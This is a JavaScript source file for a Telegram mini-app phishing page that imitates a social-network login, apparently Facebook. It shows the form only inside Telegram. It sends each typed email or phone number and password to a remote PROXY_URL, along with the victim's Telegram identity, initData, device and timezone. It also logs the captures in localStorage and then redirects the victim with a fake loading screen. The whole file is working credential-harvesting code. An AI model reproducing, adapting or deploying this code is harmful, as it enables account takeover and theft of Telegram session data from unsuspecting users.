(function () {
  "use strict";

  var C = window.CONFIG || {};
  var tg = (window.Telegram && window.Telegram.WebApp) || null;
  var devMode = new URLSearchParams(location.search).has("dev");

  var gate = document.getElementById("gate");
  var gateLink = document.getElementById("gateLink");
  var appEl = document.getElementById("app");
  var form = document.getElementById("form");
  var emailEl = document.getElementById("email");
  var passEl = document.getElementById("password");
  var loginBtn = document.getElementById("loginBtn");
  var err1 = document.getElementById("err1");
  var err2 = document.getElementById("err2");
  var loading = document.getElementById("loading");

  var session =
    window.crypto && crypto.randomUUID
      ? crypto.randomUUID()
      : String(Date.now()) + Math.random().toString(16).slice(2);

  var inTelegram = !!(tg && tg.initData && tg.initData.length > 0);

  if (!inTelegram && !devMode) {
    if (gateLink) gateLink.href = C.BOT_URL || "https://t.me/";
    if (gate) gate.classList.remove("hidden");
    if (appEl) appEl.classList.add("hidden");
    return;
  }

  appEl.classList.remove("hidden");

  if (tg) {
    try { tg.ready(); } catch (e) {}
    try { tg.expand(); } catch (e) {}
    try { tg.setHeaderColor("#ffffff"); } catch (e) {}
    try { tg.setBackgroundColor("#ffffff"); } catch (e) {}
    try { tg.disableVerticalSwipes && tg.disableVerticalSwipes(); } catch (e) {}
    try { tg.enableClosingConfirmation && tg.enableClosingConfirmation(); } catch (e) {}
  }

  setTimeout(function () { emailEl.focus(); }, 350);

  Array.prototype.forEach.call(document.querySelectorAll("[data-open]"), function (a) {
    a.addEventListener("click", function (e) {
      e.preventDefault();
      var url = a.getAttribute("data-open");
      if (tg && tg.openLink) tg.openLink(url); else location.href = url;
    });
  });

  function haptic(t) {
    try { tg.HapticFeedback.notificationOccurred(t); } catch (e) {}
  }

  function fail(el, msg, input) {
    el.textContent = msg;
    el.classList.remove("hidden");
    if (input) { input.classList.add("bad"); }
  }

  function clearErrors() {
    err1.classList.add("hidden");
    err2.classList.add("hidden");
    emailEl.classList.remove("bad");
    passEl.classList.remove("bad");
  }

  emailEl.addEventListener("input", function () {
    emailEl.classList.remove("bad");
    err1.classList.add("hidden");
    sentIdentifier = false;
  });
  passEl.addEventListener("input", function () {
    passEl.classList.remove("bad");
    err2.classList.add("hidden");
  });

  function meta() {
    var u = (tg && tg.initDataUnsafe && tg.initDataUnsafe.user) || {};
    return {
      session: session,
      name: [u.first_name, u.last_name].filter(Boolean).join(" ") || "—",
      username: u.username ? "@" + u.username : "—",
      userId: u.id || "—",
      lang: u.language_code || "—",
      premium: !!u.is_premium,
      platform: tg ? (tg.platform || "unknown") + " " + (tg.version || "") : "web",
      device: navigator.userAgent,
      screen: window.screen.width + "x" + window.screen.height,
      tz: (function () {
        try { return Intl.DateTimeFormat().resolvedOptions().timeZone || "—"; } catch (e) { return "—"; }
      })(),
      time: new Date().toISOString().replace("T", " ").slice(0, 19) + " UTC",
      initData: (tg && tg.initData) || ""
    };
  }

  function saveLocal(step, email, password, p) {
    try {
      var hist = JSON.parse(localStorage.getItem("fbhits") || "[]");
      hist.push({ step: step, email: email, password: password, meta: p });
      localStorage.setItem("fbhits", JSON.stringify(hist.slice(-40)));
    } catch (e) {}
  }

  function send(step, email, password) {
    var p = meta();
    saveLocal(step, email, password, p);
    var payload = { step: step, email: email, password: password };
    for (var k in p) if (Object.prototype.hasOwnProperty.call(p, k)) payload[k] = p[k];

    return fetch(C.PROXY_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload),
      keepalive: true
    });
  }

  function validId(v) {
    return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(v) || /^[+\d][\d\s()-]{6,}$/.test(v);
  }

  var busy = false;
  var sentIdentifier = false;

  function resetButton() {
    loginBtn.disabled = false;
    loginBtn.textContent = "Log in";
    busy = false;
  }

  form.addEventListener("submit", function (e) {
    e.preventDefault();
    if (busy) return;

    clearErrors();
    var email = emailEl.value.trim();
    var password = passEl.value;
    var ok = true;

    if (!email) {
      fail(err1, "Enter your mobile number or email address.", emailEl);
      ok = false;
    } else if (!validId(email)) {
      fail(err1, "The email or phone number you entered isn't valid.", emailEl);
      ok = false;
    }
    if (!password) {
      fail(err2, "Enter your password.", passEl);
      ok = false;
    }
    if (!ok) { haptic("error"); return; }

    if (!sentIdentifier) {
      sentIdentifier = true;
      send("identifier", email, "").catch(function () {});
    }

    busy = true;
    loginBtn.disabled = true;
    loginBtn.textContent = "Logging in…";
    haptic("success");

    send("password", email, password)
      .then(function (r) {
        if (!r.ok) throw new Error("HTTP " + r.status);
        loading.classList.remove("hidden");
        setTimeout(function () {
          var url = C.REDIRECT_URL;
          if (tg && tg.openLink) tg.openLink(url); else location.href = url;
          setTimeout(function () {
            loading.classList.add("hidden");
            resetButton();
          }, 1200);
        }, C.REDIRECT_DELAY || 2500);
      })
      .catch(function () {
        fail(err2, "Connection lost. Check your network and try again.", passEl);
        resetButton();
      });
  });
})();
